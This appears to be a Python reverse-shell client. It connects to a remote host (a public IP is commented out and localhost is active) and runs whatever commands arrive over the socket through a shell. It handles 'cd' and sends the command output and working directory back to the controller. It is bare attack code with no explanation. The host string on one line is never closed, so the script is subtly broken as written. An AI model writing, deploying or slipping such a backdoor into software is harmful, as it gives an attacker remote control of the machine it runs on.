import socket
import os
import subprocess

port = 9999 
# host = "44.203.219.159"
host = "127.0.0.1

sock = socket.socket()
sock.connect((host,port))

while True:
    data = sock.recv(1024)
    if data[0:2].decode("utf-8") == "cd":
        os.chdir(data[3:].decode("utf-8"))
    
    if len(data.decode("utf-8")) > 0:
        command = data[:].decode("utf-8")
        cmd = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stdin=subprocess.PIPE, stderr=subprocess.PIPE) # The output is stored in cmd.stdout as a byte stream.
        output_byte = cmd.stdout.read() + cmd.stderr.read()
        output_str  = str(output_byte,"utf-8") # str(byte,"utf-8") & byte.decode("utf-8")
        cur_workdir = os.getcwd() + ">"
        sock.send(str.encode(cur_workdir + output_str))

    print(output_str)